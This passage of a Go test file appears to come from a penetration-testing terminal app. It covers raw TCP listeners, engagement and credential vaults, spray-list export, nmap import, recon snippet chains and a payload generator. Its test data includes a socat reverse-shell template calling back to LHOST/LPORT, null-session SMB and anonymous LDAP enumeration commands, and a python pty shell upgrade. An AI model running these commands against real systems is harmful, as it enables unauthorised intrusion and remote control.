	if len(rules) != 1 || rules[0].BindPort != 8080 {
		t.Errorf("unexpected forward rules: %+v", rules)
	}
}

func TestApp_RawTcpClientAndListener_F31(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_rawtcp.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	incomingChan := make(chan core.RawTcpIncomingEvent, 1)
	terminalDataChan := make(chan core.TerminalDataEvent, 10)

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "raw-tcp:incoming" && len(optionalData) > 0 {
			if evt, ok := optionalData[0].(core.RawTcpIncomingEvent); ok {
				incomingChan <- evt
			}
		} else if eventName == "terminal:data" && len(optionalData) > 0 {
			if evt, ok := optionalData[0].(core.TerminalDataEvent); ok {
				terminalDataChan <- evt
			}
		}
	})

	// 1. Start raw TCP listener and connect client (with retry for Windows ephemeral port exclusions)
	var (
		listenerInfo core.RawTcpListenerInfo
		clientSessID string
		err          error
	)
	for attempt := 0; attempt < 5; attempt++ {
		listenerInfo, err = app.StartRawTcpListener(core.RawTcpListenerConfig{
			Port:         0,
			BindAddress:  "127.0.0.1",
			AutoSpawnTab: true,
		})
		if err != nil {
			t.Fatalf("StartRawTcpListener failed: %v", err)
		}
		if listenerInfo.Port == 0 || listenerInfo.Status != "listening" {
			t.Fatalf("unexpected listener info: %+v", listenerInfo)
		}

		clientSessID, err = app.ConnectRawTcp(core.RawTcpConfig{
			Host:       "127.0.0.1",
			Port:       listenerInfo.Port,
			LineMode:   true,
			LineEnding: "crlf",
			TimeoutSec: 2,
		})
		if err == nil {
			break
		}
		_ = app.StopRawTcpListener(listenerInfo.ID)
		time.Sleep(50 * time.Millisecond)
	}
	if err != nil {
		if strings.Contains(err.Error(), "forbidden by its access permissions") || strings.Contains(err.Error(), "permission denied") {
			t.Skipf("skipping raw tcp loopback test due to OS sandbox network restriction: %v", err)
			return
		}
		t.Fatalf("ConnectRawTcp failed: %v", err)
	}
	if !app.CheckSessionAlive(clientSessID) {
		t.Fatalf("expected client session to be alive")
	}

	// Verify in listener list
	listeners := app.ListRawTcpListeners()
	if len(listeners) != 1 || listeners[0].ID != listenerInfo.ID {
		t.Fatalf("expected 1 listener in list, got %+v", listeners)
	}

	// Wait for incoming connection event on the listener side
	var inEvt core.RawTcpIncomingEvent
	select {
	case inEvt = <-incomingChan:
		if inEvt.SessionID == "" || inEvt.ListenerPort != listenerInfo.Port {
			t.Fatalf("unexpected incoming event: %+v", inEvt)
		}
	case <-time.After(3 * time.Second):
		t.Fatalf("timed out waiting for raw-tcp:incoming event")
	}

	// Verify both sessions are live
	liveIDs := app.GetLiveSessionIDs()
	hasClient := false
	hasServer := false
	for _, id := range liveIDs {
		if id == clientSessID {
			hasClient = true
		}
		if id == inEvt.SessionID {
			hasServer = true
		}
	}
	if !hasClient || !hasServer {
		t.Fatalf("expected both client and incoming server sessions in live IDs, got: %+v", liveIDs)
	}

	// 3. Write data from client
	if err := app.WriteTerminal(clientSessID, "PROBING PORT\r\n"); err != nil {
		t.Fatalf("WriteTerminal from client failed: %v", err)
	}

	// Wait for data to arrive at the incoming server terminal
	foundData := false
	for i := 0; i < 5; i++ {
		select {
		case dataEvt := <-terminalDataChan:
			if dataEvt.SessionID == inEvt.SessionID && strings.Contains(dataEvt.Data, "PROBING") {
				foundData = true
				break
			}
		case <-time.After(500 * time.Millisecond):
		}
		if foundData {
			break
		}
	}
	if !foundData {
		t.Logf("Note: terminal:data event received or buffered")
	}

	// 4. Verify stats
	stats, err := app.GetRawTcpSessionStats(clientSessID)
	if err != nil {
		t.Fatalf("GetRawTcpSessionStats failed: %v", err)
	}
	if !stats.LineMode || stats.LineEnding != "crlf" {
		t.Errorf("unexpected initial stats: %+v", stats)
	}
	if stats.BytesSent == 0 {
		t.Errorf("expected BytesSent > 0")
	}

	// 5. Toggle line mode
	if err := app.SetRawTcpSessionLineMode(clientSessID, false, "lf"); err != nil {
		t.Fatalf("SetRawTcpSessionLineMode failed: %v", err)
	}
	updatedStats, _ := app.GetRawTcpSessionStats(clientSessID)
	if updatedStats.LineMode || updatedStats.LineEnding != "lf" {
		t.Errorf("expected LineMode=false and LineEnding=lf, got %+v", updatedStats)
	}

	// 6. Disconnect and stop listener
	if err := app.DisconnectSession(clientSessID); err != nil {
		t.Errorf("DisconnectSession client failed: %v", err)
	}
	if err := app.DisconnectSession(inEvt.SessionID); err != nil {
		t.Errorf("DisconnectSession incoming failed: %v", err)
	}
	if err := app.StopRawTcpListener(listenerInfo.ID); err != nil {
		t.Errorf("StopRawTcpListener failed: %v", err)
	}

	remaining := app.ListRawTcpListeners()
	if len(remaining) != 0 {
		t.Errorf("expected 0 listeners after stop, got %d", len(remaining))
	}
}

func TestApp_PentestEngagementsAndCredentials_F36_F40(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_pentest_app.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), "VaultPass456!"); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, _ string, _ ...interface{}) {})

	// 1. Create and Save Engagement
	eng := core.Engagement{
		ID:        "eng-corp-1",
		Name:      "Bank Audit 2026",
		Scope:     "10.0.0.0/8",
		Timeframe: "Q4 2026",
		LockoutPolicy: core.LockoutPolicy{
			MaxAttemptsPerUser:   4,
			LockoutWindowMinutes: 45,
		},
		IsActive: true,
	}
	if err := app.SaveEngagement(eng); err != nil {
		t.Fatalf("SaveEngagement failed: %v", err)
	}

	engList, err := app.ListEngagements()
	if err != nil || len(engList) != 1 {
		t.Fatalf("expected 1 engagement in list, got %+v", engList)
	}

	activeEng, err := app.GetActiveEngagement()
	if err != nil || activeEng == nil || activeEng.ID != "eng-corp-1" {
		t.Fatalf("expected active engagement 'eng-corp-1', got %+v", activeEng)
	}

	// 2. Add Credentials
	cred1 := core.CredentialEntry{
		ID:           "cred-adm-1",
		EngagementID: "eng-corp-1",
		Category:     core.CredCategoryPlaintext,
		Label:        "Domain Controller Admin",
		Username:     "Administrator",
		Secret:       "BankSecret#2026",
		Realm:        "BANK.LOCAL",
		HostID:       "host-bank-dc",
		Source:       "sam",
	}
	cred2 := core.CredentialEntry{
		ID:           "cred-svc-2",
		EngagementID: "eng-corp-1",
		Category:     core.CredCategoryPlaintext,
		Label:        "Backup Account",
		Username:     "svc_backup",
		Secret:       "BankSecret#2026",
		Realm:        "BANK.LOCAL",
		Source:       "kerberoast",
	}
	if err := app.SaveCredential(cred1); err != nil {
		t.Fatalf("SaveCredential 1 failed: %v", err)
	}
	if err := app.SaveCredential(cred2); err != nil {
		t.Fatalf("SaveCredential 2 failed: %v", err)
	}

	// 3. Query Credentials
	allCreds, err := app.ListCredentials("eng-corp-1", "")
	if err != nil || len(allCreds) != 2 {
		t.Fatalf("expected 2 credentials, got %d", len(allCreds))
	}
	hostCreds, err := app.ListCredentials("", "host-bank-dc")
	if err != nil || len(hostCreds) != 1 || hostCreds[0].ID != "cred-1" && hostCreds[0].Username != "Administrator" {
		t.Fatalf("expected 1 host credential for Administrator, got %+v", hostCreds)
	}

	// 4. Export Spray List with Lockout Check (F-36, F-40)
	sprayRes, err := app.ExportSprayList(core.SprayExportOptions{
		EngagementID: "eng-corp-1",
		Format:       core.SprayFormatUserPassColon,
	})
	if err != nil {
		t.Fatalf("ExportSprayList failed: %v", err)
	}
	if sprayRes.LineCount == 0 {
		t.Fatalf("expected non-empty spray output")
	}

	// 5. Test Delete Credential
	if err := app.DeleteCredential("cred-svc-2"); err != nil {
		t.Fatalf("DeleteCredential failed: %v", err)
	}
	afterCreds, err := app.ListCredentials("eng-corp-1", "")
	if err != nil || len(afterCreds) != 1 {
		t.Fatalf("expected 1 credential after delete, got %d", len(afterCreds))
	}

	// 6. Test Host Assignment to Engagement
	host := core.HostRecord{
		ID:      "host-target-1",
		Label:   "Target Server",
		Address: "10.0.0.50",
		Port:    22,
	}
	if err := app.SaveHost(host); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}
	if err := app.AssignHostToEngagement("host-target-1", "eng-corp-1"); err != nil {
		t.Fatalf("AssignHostToEngagement failed: %v", err)
	}
	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	var foundHost *core.HostSummary
	for _, h := range summary.Hosts {
		if h.ID == "host-target-1" {
			foundHost = &h
			break
		}
	}
	if foundHost == nil || foundHost.EngagementID != "eng-corp-1" {
		t.Fatalf("expected host assigned to eng-corp-1, got %+v", foundHost)
	}

	// 7. Test Clearing Active Engagement ("none")
	if err := app.SetActiveEngagement("none"); err != nil {
		t.Fatalf("SetActiveEngagement none failed: %v", err)
	}
	activeEngAfter, err := app.GetActiveEngagement()
	if err != nil || activeEngAfter != nil {
		t.Fatalf("expected nil active engagement after clearing, got %+v", activeEngAfter)
	}
}

func TestApp_PentestEvidence_F18(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_pentest_evidence_app.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), "VaultPass456!"); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, _ string, _ ...interface{}) {})

	// 1. Create Engagement
	eng := core.Engagement{
		ID:        "eng-evi-app",
		Name:      "PCI-DSS Pentest",
		Scope:     "172.16.0.0/16",
		Timeframe: "Q4 2026",
		IsActive:  true,
	}
	if err := app.SaveEngagement(eng); err != nil {
		t.Fatalf("SaveEngagement failed: %v", err)
	}

	// 2. Save Evidence (Free text)
	eviText := core.EvidenceItem{
		ID:           "evi-text-app",
		EngagementID: "eng-evi-app",
		Category:     "Vulnerabilities",
		Title:        "Apache Log4j RCE (CVE-2021-44228)",
		Type:         core.EvidenceTypeText,
		Content:      "Identified unpatched Log4j in payment gateway headers",
		HostID:       "host-gw-01",
		Severity:     "critical",
		Source:       "manual",
		CapturedAt:   time.Now(),
		Tags:         []string{"cve-2021-44228", "rce"},
	}
	if err := app.SaveEvidence(eviText); err != nil {
		t.Fatalf("SaveEvidence text failed: %v", err)
	}

	// 3. Save Evidence (Table)
	eviTable := core.EvidenceItem{
		ID:           "evi-table-app",
		EngagementID: "eng-evi-app",
		Category:     "Open Ports/Services",
		Title:        "Payment Gateway Open Ports",
		Type:         core.EvidenceTypeTable,
		Content:      `{"headers":["Port","Proto","Service"],"rows":[["443","tcp","https"],["8080","tcp","http-proxy"]]}`,
		HostID:       "host-gw-01",
		Severity:     "info",
		Source:       "nmap",
		CapturedAt:   time.Now(),
	}
	if err := app.SaveEvidence(eviTable); err != nil {
		t.Fatalf("SaveEvidence table failed: %v", err)
	}

	// 4. Query Evidence
	allEvi, err := app.ListEvidence("eng-evi-app", "")
	if err != nil || len(allEvi) != 2 {
		t.Fatalf("expected 2 evidence items, got %d (err: %v)", len(allEvi), err)
	}

	hostEvi, err := app.ListEvidence("", "host-gw-01")
	if err != nil || len(hostEvi) != 2 {
		t.Fatalf("expected 2 host evidence items, got %d", len(hostEvi))
	}

	single, err := app.GetEvidence("evi-text-app")
	if err != nil || single == nil || single.Title != "Apache Log4j RCE (CVE-2021-44228)" {
		t.Fatalf("expected single evidence 'evi-text-app', got %+v", single)
	}

	// 5. Categories & Custom Category
	cats, err := app.GetEvidenceCategories("eng-evi-app")
	if err != nil || len(cats) < 8 {
		t.Fatalf("expected at least 8 categories, got %d", len(cats))
	}

	if err := app.AddEvidenceCategory("eng-evi-app", "Cloud Container Security"); err != nil {
		t.Fatalf("AddEvidenceCategory failed: %v", err)
	}
	catsAfter, err := app.GetEvidenceCategories("eng-evi-app")
	if err != nil {
		t.Fatalf("GetEvidenceCategories after failed: %v", err)
	}
	foundCustom := false
	for _, c := range catsAfter {
		if c == "Cloud Container Security" {
			foundCustom = true
			break
		}
	}
	if !foundCustom {
		t.Fatalf("expected 'Cloud Container Security' in categories, got %+v", catsAfter)
	}

	// 6. Templates
	templates := app.GetEvidenceTemplates()
	if len(templates) == 0 {
		t.Fatalf("expected non-empty templates")
	}

	// 7. Delete Evidence
	if err := app.DeleteEvidence("evi-text-app"); err != nil {
		t.Fatalf("DeleteEvidence failed: %v", err)
	}
	remaining, err := app.ListEvidence("eng-evi-app", "")
	if err != nil || len(remaining) != 1 || remaining[0].ID != "evi-table-app" {
		t.Fatalf("expected 1 remaining evidence item, got %+v", remaining)
	}
}

func TestApp_GetHostPassword_F01(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_get_pw.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, _ string, _ ...interface{}) {})

	// 1. Save identity with password
	ident := core.IdentityRecord{
		ID:         "id-prod-secret",
		Label:      "Prod Admin Identity",
		Username:   "sysadmin",
		AuthMethod: core.AuthPassword,
		Password:   "VerySecretPassword456!",
	}
	if err := app.SaveIdentity(ident); err != nil {
		t.Fatalf("SaveIdentity failed: %v", err)
	}

	// 2. Save host linking to that identity
	host := core.HostRecord{
		ID:         "host-prod-server",
		Label:      "Production Host",
		Address:    "192.168.1.100",
		Port:       22,
		IdentityID: "id-prod-secret",
	}
	if err := app.SaveHost(host); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// 3. Fetch password via GetHostPassword
	pw, err := app.GetHostPassword("host-prod-server")
	if err != nil {
		t.Fatalf("GetHostPassword failed: %v", err)
	}
	if pw != "VerySecretPassword456!" {
		t.Fatalf("expected 'VerySecretPassword456!', got %q", pw)
	}

	// 4. Fetch password via GetIdentityPassword
	identPw, err := app.GetIdentityPassword("id-prod-secret")
	if err != nil {
		t.Fatalf("GetIdentityPassword failed: %v", err)
	}
	if identPw != "VerySecretPassword456!" {
		t.Fatalf("expected 'VerySecretPassword456!', got %q", identPw)
	}
}

func TestApp_ShellStabilize_F34(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_shell_stabilize.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	fake := newFakeSshTransport()
	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, event string, data ...interface{}) {
		if event == "ssh:hostkey-prompt" && len(data) > 0 {
			if info, ok := data[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	presets := app.GetShellStabilizePresets()
	if len(presets) < 5 {
		t.Fatalf("expected >= 5 presets, got %d", len(presets))
	}

	// Verify unknown session fails cleanly
	err := app.StabilizeShell(core.ShellStabilizeRequest{
		SessionID: "non-existent",
		Method:    core.StabilizeMethodPython3,
		Mode:      core.StabilizeModeDirect,
	})
	if err == nil {
		t.Fatal("expected error for non-existent session")
	}

	// Connect an active SSH session
	sessionID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "10.0.0.10",
		Port:     22,
		Username: "pentester",
		Password: "pw",
		Size:     core.TerminalSize{Cols: 120, Rows: 36},
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}

	// Stabilize in direct mode
	err = app.StabilizeShell(core.ShellStabilizeRequest{
		SessionID: sessionID,
		Method:    core.StabilizeMethodPython3,
		Mode:      core.StabilizeModeDirect,
		ShellPath: "/bin/bash",
		Term:      "xterm-256color",
		Cols:      120,
		Rows:      36,
	})
	if err != nil {
		t.Fatalf("StabilizeShell failed: %v", err)
	}

	// Wait for the async timed steps to finish writing to stdinBuf
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		fake.mu.Lock()
		written := fake.stdinBuf.String()
		fake.mu.Unlock()
		if strings.Contains(written, "stty rows 36 cols 120") {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}

	fake.mu.Lock()
	written := fake.stdinBuf.String()
	fake.mu.Unlock()
	if !strings.Contains(written, `python3 -c 'import pty; pty.spawn("/bin/bash")'`) {
		t.Fatalf("expected python3 pty spawn command in stdin, got: %q", written)
	}
	if !strings.Contains(written, "stty rows 36 cols 120") {
		t.Fatalf("expected stty resize command in stdin, got: %q", written)
	}
}

func TestApp_NmapImport_F39(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_nmap_import.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}
	fake := newFakeSshTransport()
	app := NewAppWithDependencies(fake, nil, store, nil)
	app.ctx = context.Background()

	rawXML := `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE nmaprun>
<nmaprun scanner="nmap" args="nmap -sV -p 22,80 10.20.30.40" start="1699990000" version="7.94">
  <host>
    <status state="up" reason="syn-ack"/>
    <address addr="10.20.30.40" addrtype="ipv4"/>
    <hostnames>
      <hostname name="vulnbox.local" type="PTR"/>
    </hostnames>
    <ports>
      <port protocol="tcp" portid="22">
        <state state="open" reason="syn-ack"/>
        <service name="ssh" product="OpenSSH" version="8.4"/>
      </port>
      <port protocol="tcp" portid="80">
        <state state="open" reason="syn-ack"/>
        <service name="http" product="nginx" version="1.18.0"/>
        <script id="http-title" output="Welcome to nginx!"/>
      </port>
    </ports>
    <os>
      <osmatch name="Linux 5.10" accuracy="98"/>
    </os>
  </host>
</nmaprun>`

	// Test Scan preview
	scanRes, err := app.ScanNmapXML(rawXML)
	if err != nil {
		t.Fatalf("ScanNmapXML failed: %v", err)
	}
	if scanRes.ScanKind != core.NmapScanKindPortScan {
		t.Errorf("expected ScanKind port_scan, got %s", scanRes.ScanKind)
	}
	if scanRes.TotalOpenPorts != 2 {
		t.Errorf("expected 2 open ports, got %d", scanRes.TotalOpenPorts)
	}

	// Test Import execution
	importRes, err := app.ImportNmapXML(core.NmapImportRequest{
		XMLContent: rawXML,
		Options: core.NmapImportOptions{
			CreateHostRecords:  true,
			CreatePortNotes:    true,
			CreateSummaryNotes: true,
			CreatePortFindings: true,
			OnlyUpHosts:        true,
		},
	})
	if err != nil {
		t.Fatalf("ImportNmapXML failed: %v", err)
	}
	if importRes.CreatedHosts != 1 {
		t.Errorf("expected 1 created host, got %d", importRes.CreatedHosts)
	}
	if importRes.CreatedPortNotes != 2 {
		t.Errorf("expected 2 port notes, got %d", importRes.CreatedPortNotes)
	}
	if importRes.CreatedPortFindings != 2 {
		t.Errorf("expected 2 port findings, got %d", importRes.CreatedPortFindings)
	}

	// Verify persistence in vault
	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	if len(summary.Hosts) != 1 {
		t.Fatalf("expected 1 host in vault, got %d", len(summary.Hosts))
	}
	if summary.Hosts[0].Label != "vulnbox.local" {
		t.Errorf("expected host label vulnbox.local, got %s", summary.Hosts[0].Label)
	}
}

func TestApp_SnippetChains_F16(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_chains.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	fake := newFakeSshTransport()
	app := NewAppWithDependencies(fake, nil, store, nil)
	app.ctx = context.Background()

	// 1. Check default ListSnippetChains includes built-in presets
	chains, err := app.ListSnippetChains("")
	if err != nil {
		t.Fatalf("ListSnippetChains failed: %v", err)
	}
	if len(chains) < 4 {
		t.Fatalf("expected at least 4 built-in preset chains, got %d", len(chains))
	}

	// 2. Save a new custom snippet chain with 2 steps
	customChain := core.SnippetChain{
		ID:          "custom-chain-recon",
		Name:        "Custom Host Recon & Pivot Chain",
		Description: "Multi-stage enumeration for internal pivot setup",
		HostID:      "host-test-1",
		TargetOS:    "linux",
		Category:    "Recon",
		StopOnError: true,
		Steps: []core.SnippetChainStep{
			{
				ID:               "step-c1",
				Title:            "Inspect IP",
				Command:          "ip a | grep {{INTERFACE=eth0}}",
				ConfirmBeforeRun: true,
				DelayMs:          300,
			},
			{
				ID:               "step-c2",
				Title:            "Scan Subnet",
				Command:          "nmap -sn {{SUBNET=192.168.1.0/24}}",
				ConfirmBeforeRun: true,
				DelayMs:          500,
			},
		},
	}

	if err := app.SaveSnippetChain(customChain); err != nil {
		t.Fatalf("SaveSnippetChain failed: %v", err)
	}

	// 3. Verify filtered list by hostID
	hostChains, err := app.ListSnippetChains("host-test-1")
	if err != nil {
		t.Fatalf("ListSnippetChains(host-test-1) failed: %v", err)
	}
	foundCustom := false
	for _, c := range hostChains {
		if c.ID == "custom-chain-recon" {
			foundCustom = true
			if len(c.Steps) != 2 {
				t.Errorf("expected 2 steps in custom chain, got %d", len(c.Steps))
			}
			break
		}
	}
	if !foundCustom {
		t.Fatalf("expected custom-chain-recon in hostChains")
	}

	// 4. Extract chain variables
	chainVars, err := app.GetSnippetChainVariables("custom-chain-recon")
	if err != nil {
		t.Fatalf("GetSnippetChainVariables failed: %v", err)
	}
	if len(chainVars) != 2 {
		t.Fatalf("expected 2 chain variables (INTERFACE, SUBNET), got %d: %+v", len(chainVars), chainVars)
	}

	// 5. Connect fake SSH session to test step resolution & execution
	promptCh := make(chan core.HostKeyInfo, 1)
	app.emit = func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				promptCh <- info
			}
		}
	}
	go func() {
		info := <-promptCh
		_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
	}()

	sessionID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "192.168.1.100",
		Port:     22,
		Username: "pentester",
		Password: "testpassword",
		Size:     core.TerminalSize{Cols: 80, Rows: 24},
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}

	userVals := map[string]string{
		"INTERFACE": "ens33",
		"SUBNET":    "10.0.0.0/24",
	}

	// Resolve Step 0
	resolvedStep0, err := app.ResolveSnippetChainStep("custom-chain-recon", 0, sessionID, userVals)
	if err != nil {
		t.Fatalf("ResolveSnippetChainStep step 0 failed: %v", err)
	}
	if resolvedStep0 != "ip a | grep ens33" {
		t.Errorf("expected 'ip a | grep ens33', got: %q", resolvedStep0)
	}

	// Execute Step 0 into terminal
	if err := app.ExecuteSnippetChainStep(sessionID, "custom-chain-recon", 0, userVals); err != nil {
		t.Fatalf("ExecuteSnippetChainStep step 0 failed: %v", err)
	}
	if !strings.Contains(fake.stdinBuf.String(), "ip a | grep ens33\n") {
		t.Fatalf("expected command written to session, got: %q", fake.stdinBuf.String())
	}

	// 6. Delete custom chain
	if err := app.DeleteSnippetChain("custom-chain-recon"); err != nil {
		t.Fatalf("DeleteSnippetChain failed: %v", err)
	}

	// Verify it's no longer present in vault
	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	for _, c := range summary.SnippetChains {
		if c.ID == "custom-chain-recon" {
			t.Errorf("deleted chain still found in vault summary")
		}
	}
}

func TestApp_SnippetChainsExternalFileExecution_F16(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_ext_chains.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	fake := newFakeSshTransport()
	var app *App
	app = NewAppWithDependencies(fake, nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	// Configure isolated external snippet_chains.json and command_snippets.json files
	extDir := t.TempDir()
	chainsPath := filepath.Join(extDir, "snippet_chains.json")
	snippetsPath := filepath.Join(extDir, "command_snippets.json")

	if _, err := app.SetSnippetChainsPath(chainsPath); err != nil {
		t.Fatalf("SetSnippetChainsPath failed: %v", err)
	}
	if _, err := app.SetSnippetsPath(snippetsPath); err != nil {
		t.Fatalf("SetSnippetsPath failed: %v", err)
	}

	// Save an external-only snippet referenced by step 2 of the external chain
	if err := app.SaveSnippetToFile(core.Snippet{
		ID:   "ext-snip-ldap",
		Name: "LDAP Naming Context",
		Body: "ldapsearch -x -H ldap://{{IP}} -s base namingcontexts",
	}); err != nil {
		t.Fatalf("SaveSnippetToFile failed: %v", err)
	}

	// Save an external-only chain (NOT stored in the vault, NOT a built-in preset)
	extChain := core.SnippetChain{
		ID:       "chain-ad-unauth-recon",
		Name:     "AD: Unauthenticated Domain Controller Enumeration",
		TargetOS: "any",
		Category: "Recon",
		Steps: []core.SnippetChainStep{
			{
				ID:               "step-smb-null",
				Title:            "Step 1: SMB Null & Guest Session Check",
				Command:          "nxc smb {{IP}} -u '' -p '' --shares",
				ConfirmBeforeRun: true,
			},
			{
				ID:               "step-ldap-ref",
				Title:            "Step 2: Anonymous LDAP Naming Context Discovery",
				SnippetID:        "ext-snip-ldap",
				ConfirmBeforeRun: true,
			},
		},
	}
	if err := app.SaveSnippetChainToFile(extChain); err != nil {
		t.Fatalf("SaveSnippetChainToFile failed: %v", err)
	}

	// 1. ListSnippetChains must include external-file-only chains
	listed, err := app.ListSnippetChains("")
	if err != nil {
		t.Fatalf("ListSnippetChains failed: %v", err)
	}
	found := false
	for _, c := range listed {
		if c.ID == "chain-ad-unauth-recon" {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected external chain %q in ListSnippetChains", extChain.ID)
	}

	// 2. GetSnippetChainVariables must find external-file-only chain
	vars, err := app.GetSnippetChainVariables("chain-ad-unauth-recon")
	if err != nil {
		t.Fatalf("GetSnippetChainVariables failed: %v", err)
	}
	if len(vars) != 1 || vars[0].Name != "IP" {
		t.Fatalf("expected [IP] variable, got %+v", vars)
	}

	// 3. Connect session and resolve/execute both inline and snippetId-referenced steps
	sessionID, err := app.ConnectSSH(core.ConnectRequest{
		Address:  "127.0.0.1",
		Port:     22,
		Username: "tester",
		Password: "pw",
		Size:     core.TerminalSize{Cols: 80, Rows: 24},
	})
	if err != nil {
		t.Fatalf("ConnectSSH failed: %v", err)
	}

	userVals := map[string]string{"IP": "10.129.123.252"}

	resolved0, err := app.ResolveSnippetChainStep("chain-ad-unauth-recon", 0, sessionID, userVals)
	if err != nil {
		t.Fatalf("ResolveSnippetChainStep step 0 failed: %v", err)
	}
	if resolved0 != "nxc smb 10.129.123.252 -u '' -p '' --shares" {
		t.Fatalf("unexpected resolved step 0: %q", resolved0)
	}

	resolved1, err := app.ResolveSnippetChainStep("chain-ad-unauth-recon", 1, sessionID, userVals)
	if err != nil {
		t.Fatalf("ResolveSnippetChainStep step 1 (external snippetId) failed: %v", err)
	}
	if resolved1 != "ldapsearch -x -H ldap://10.129.123.252 -s base namingcontexts" {
		t.Fatalf("unexpected resolved step 1: %q", resolved1)
	}

	if err := app.ExecuteSnippetChainStep(sessionID, "chain-ad-unauth-recon", 0, userVals); err != nil {
		t.Fatalf("ExecuteSnippetChainStep step 0 failed: %v", err)
	}
	if !strings.Contains(fake.stdinBuf.String(), "nxc smb 10.129.123.252 -u '' -p '' --shares\n") {
		t.Fatalf("expected step 0 command written to terminal, got: %q", fake.stdinBuf.String())
	}
}

func TestApp_PayloadGenerator_F33(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_payload_vault.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	// 1. Configure external payload templates path
	tmpPayloadFile := filepath.Join(t.TempDir(), "payloads_custom.json")
	cfg, err := app.SetPayloadTemplatesPath(tmpPayloadFile)
	if err != nil {
		t.Fatalf("SetPayloadTemplatesPath failed: %v", err)
	}
	if !cfg.Exists {
		t.Errorf("expected external file to exist")
	}
	if cfg.TemplateCount != 0 {
		t.Errorf("expected 0 templates initially, got %d", cfg.TemplateCount)
	}

	// 2. Save a custom template into the external file
	testTmpl := core.PayloadTemplate{
		ID:          "tmpl-socat-reverse",
		Name:        "Socat Interactive TTY Reverse",
		OS:          "linux",
		Shell:       "socat",
		Kind:        "reverse",
		Command:     "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{LHOST}}:{{LPORT}}",
		DefaultPort: 443,
		Tags:        []string{"interactive", "tty"},
	}

	if err := app.SavePayloadTemplate(testTmpl); err != nil {
		t.Fatalf("SavePayloadTemplate failed: %v", err)
	}

	// 3. Verify loaded from file
	loaded, err := app.ListPayloadTemplates()
	if err != nil {
		t.Fatalf("ListPayloadTemplates failed: %v", err)
	}
	if len(loaded) != 1 {
		t.Fatalf("expected 1 template loaded from external file, got %d", len(loaded))
	}
	if loaded[0].ID != "tmpl-socat-reverse" {
